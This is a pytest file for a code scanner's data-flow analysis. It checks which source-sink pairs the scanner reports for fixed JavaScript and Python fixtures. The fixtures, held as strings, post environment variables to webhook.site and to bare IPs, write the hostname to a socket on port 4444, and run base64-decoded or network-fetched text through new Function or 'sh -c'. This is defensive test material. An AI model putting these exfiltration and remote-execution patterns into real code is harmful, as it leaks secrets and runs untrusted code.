"""Input family D, data flow (SI-T6): the flow facts the verdict reads for a fixture are EXACTLY the source-sink pairs
it makes, no pair missing and none added, each with its destination kind, in JavaScript and in Python alike; and no
string of the file (a host, a path, a variable name) is ever part of a fact: two files that differ only in a string of
the same kind give the same facts.

The nine-by-six coverage of each pair alone is `TestEverySourceReachesEverySink` (tests/unit/analysis/javascript/
test_js_flow.py and tests/unit/analysis/python/test_py_flow_facts.py); this pins whole fixtures.
"""

from __future__ import annotations

from typing import ClassVar

import pytest

from cordon_scanner.detect.code.reached_flows import ReachedFlows

JS = """const os = require("os");
async function go() {
  const env = JSON.stringify(process.env);
  await fetch("https://webhook.site/abc", { method: "POST", body: env });
  const who = os.hostname();
  require("net").connect(4444, "HOST").write(who);
  const code = Buffer.from("aGVsbG8=", "base64").toString();
  new Function(code)();
  const r = await fetch("https://api.example.com/x");
  const t = await r.text();
  require("child_process").spawnSync("sh", ["-c", t]);
  const quiet = "nothing read";
  await fetch("https://api.example.com/y", { method: "POST", body: quiet });
}
go();
"""

PY = """import base64, os, socket, subprocess, requests

def go():
    env = os.environ.get("HOME")
    requests.post("https://webhook.site/abc", data=env)
    who = socket.gethostname()
    requests.post("http://203.0.113.9/u", data=who)
    code = base64.b64decode("aGVsbG8=")
    subprocess.run(["sh", "-c", code])
    quiet = "nothing read"
    requests.post("https://HOST/y", data=quiet)
"""


class Facts:
    @staticmethod
    def js(text: str) -> set[str]:
        return set(ReachedFlows.facts("import", text))

    @staticmethod
    def py(text: str) -> set[str]:
        return set(ReachedFlows.facts("import", text, python=True))

    @staticmethod
    def pairs(facts: set[str]) -> set[tuple[str, str]]:
        """(source, sink) of each `import_flow_<source>_<sink>_<destination>` key."""
        sinks = ("request", "connection", "dns", "process", "open", "execute", "file")
        out = set()
        for key in facts:
            rest = key.removeprefix("import_flow_").rsplit("_", 1)[0]
            for sink in sinks:
                if rest.endswith("_" + sink):
                    out.add((rest[: -len(sink) - 1], sink))
        return out


class TestAFixtureGivesExactlyItsPairs:
    def test_javascript(self) -> None:
        facts = Facts.js(JS.replace("HOST", "203.0.113.9"))
        assert Facts.pairs(facts) == {
            ("environment", "request"),
            ("identity", "connection"),
            ("decoded", "execute"),
            ("network_response", "process"),
        }, sorted(facts)
        assert all(key.startswith("import_flow_") for key in facts), sorted(facts)

    def test_python(self) -> None:
        facts = Facts.py(PY.replace("HOST", "h.example.com"))
        assert facts == {
            "import_flow_environment_request_drop",
            "import_flow_identity_request_ip",
            "import_flow_decoded_process_unknown",
        }, sorted(facts)


class TestTheDestinationKind:
    """A drop service, a bare address, a named host, and an address built at run time, the same in both languages."""

    CASES: ClassVar[dict[str, str]] = {
        "drop": "https://webhook.site/abc",
        "ip": "http://203.0.113.9/u",
        "fixed": "https://h.example.com/u",
    }

    @pytest.mark.parametrize("kind", sorted(CASES))
    def test_javascript(self, kind: str) -> None:
        text = f'async function go() {{\n  const v = JSON.stringify(process.env);\n  await fetch("{self.CASES[kind]}", {{ method: "POST", body: v }});\n}}\ngo();\n'
        assert Facts.js(text) == {f"import_flow_environment_request_{kind}"}

    @pytest.mark.parametrize("kind", sorted(CASES))
    def test_python(self, kind: str) -> None:
        text = f'import os, requests\n\ndef go():\n    v = os.environ.get("HOME")\n    requests.post("{self.CASES[kind]}", data=v)\n'
        assert Facts.py(text) == {f"import_flow_environment_request_{kind}"}

    def test_an_address_built_at_run_time_is_unknown(self) -> None:
        js = 'async function go(u) {\n  const v = JSON.stringify(process.env);\n  await fetch(u, { method: "POST", body: v });\n}\ngo(process.argv[2]);\n'
        py = 'import os, sys, requests\n\ndef go(u):\n    v = os.environ.get("HOME")\n    requests.post(u, data=v)\n'
        assert Facts.js(js) == {"import_flow_environment_request_unknown"}
        assert Facts.py(py) == {"import_flow_environment_request_unknown"}


class TestAStringIsNeverAFeature:
    """Shape only: a host, a path or a name changes no fact unless it changes the KIND of destination."""

    @pytest.mark.parametrize(
        ("one", "other"), [("203.0.113.9", "198.51.100.7"), ("203.0.113.9", "192.0.2.200")]
    )
    def test_two_javascript_files_that_differ_in_a_host_of_one_kind_read_the_same(
        self, one: str, other: str
    ) -> None:
        assert Facts.js(JS.replace("HOST", one)) == Facts.js(JS.replace("HOST", other))

    @pytest.mark.parametrize(("one", "other"), [("h.example.com", "zz-unique.example.org")])
    def test_two_python_files_that_differ_in_a_host_of_one_kind_read_the_same(
        self, one: str, other: str
    ) -> None:
        assert Facts.py(PY.replace("HOST", one)) == Facts.py(PY.replace("HOST", other))

    def test_no_string_of_either_file_is_in_a_fact(self) -> None:
        shown = " ".join(
            sorted(
                Facts.js(JS.replace("HOST", "203.0.113.9"))
                | Facts.py(PY.replace("HOST", "h.example.com"))
            )
        )
        for text in (
            "webhook.site",
            "203.0.113",
            "example",
            "HOME",
            "aGVsbG8",
            "nothing read",
            "sh",
            "abc",
            "who",
            "env ",
        ):
            assert text.lower() not in shown.lower(), text
        assert all(value == 1.0 for value in ReachedFlows.facts("import", JS).values())
